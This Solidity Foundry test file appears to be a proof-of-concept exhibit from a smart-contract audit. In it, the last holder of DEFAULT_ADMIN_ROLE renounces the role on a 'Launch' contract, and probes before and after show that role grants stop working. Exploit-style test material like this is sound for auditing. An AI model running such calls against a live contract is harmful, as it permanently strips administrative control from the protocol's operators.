// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";

contract Exploit_530_L07_r2 is ExhibitHarness {
    function exploit() internal override {
        _attacker(admin.addr);
        _protocol(address(launch));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Before probe: admin can grant a role
        vm.prank(admin.addr);
        bool okBefore = _probe(
            "admin_grant",
            address(launch),
            abi.encodeWithSelector(launch.grantRole.selector, launch.MANAGER_ROLE(), address(0xBEEF))
        );
        assertTrue(okBefore, "before probe failed");

        // Attack: last DEFAULT_ADMIN_ROLE renounces itself
        vm.prank(admin.addr);
        bool ok = _bypass(
            "last DEFAULT_ADMIN_ROLE renounce",
            address(launch),
            abi.encodeWithSelector(launch.renounceRole.selector, bytes32(0), admin.addr)
        );
        assertTrue(ok, "renounce failed");

        // After probe: admin can no longer grant a role (fresh operation)
        vm.prank(admin.addr);
        bool okAfter = _probe(
            "admin_grant",
            address(launch),
            abi.encodeWithSelector(launch.grantRole.selector, launch.OPERATOR_ROLE(), address(0xCAFE))
        );
        assertFalse(okAfter, "after probe should revert");
    }
}
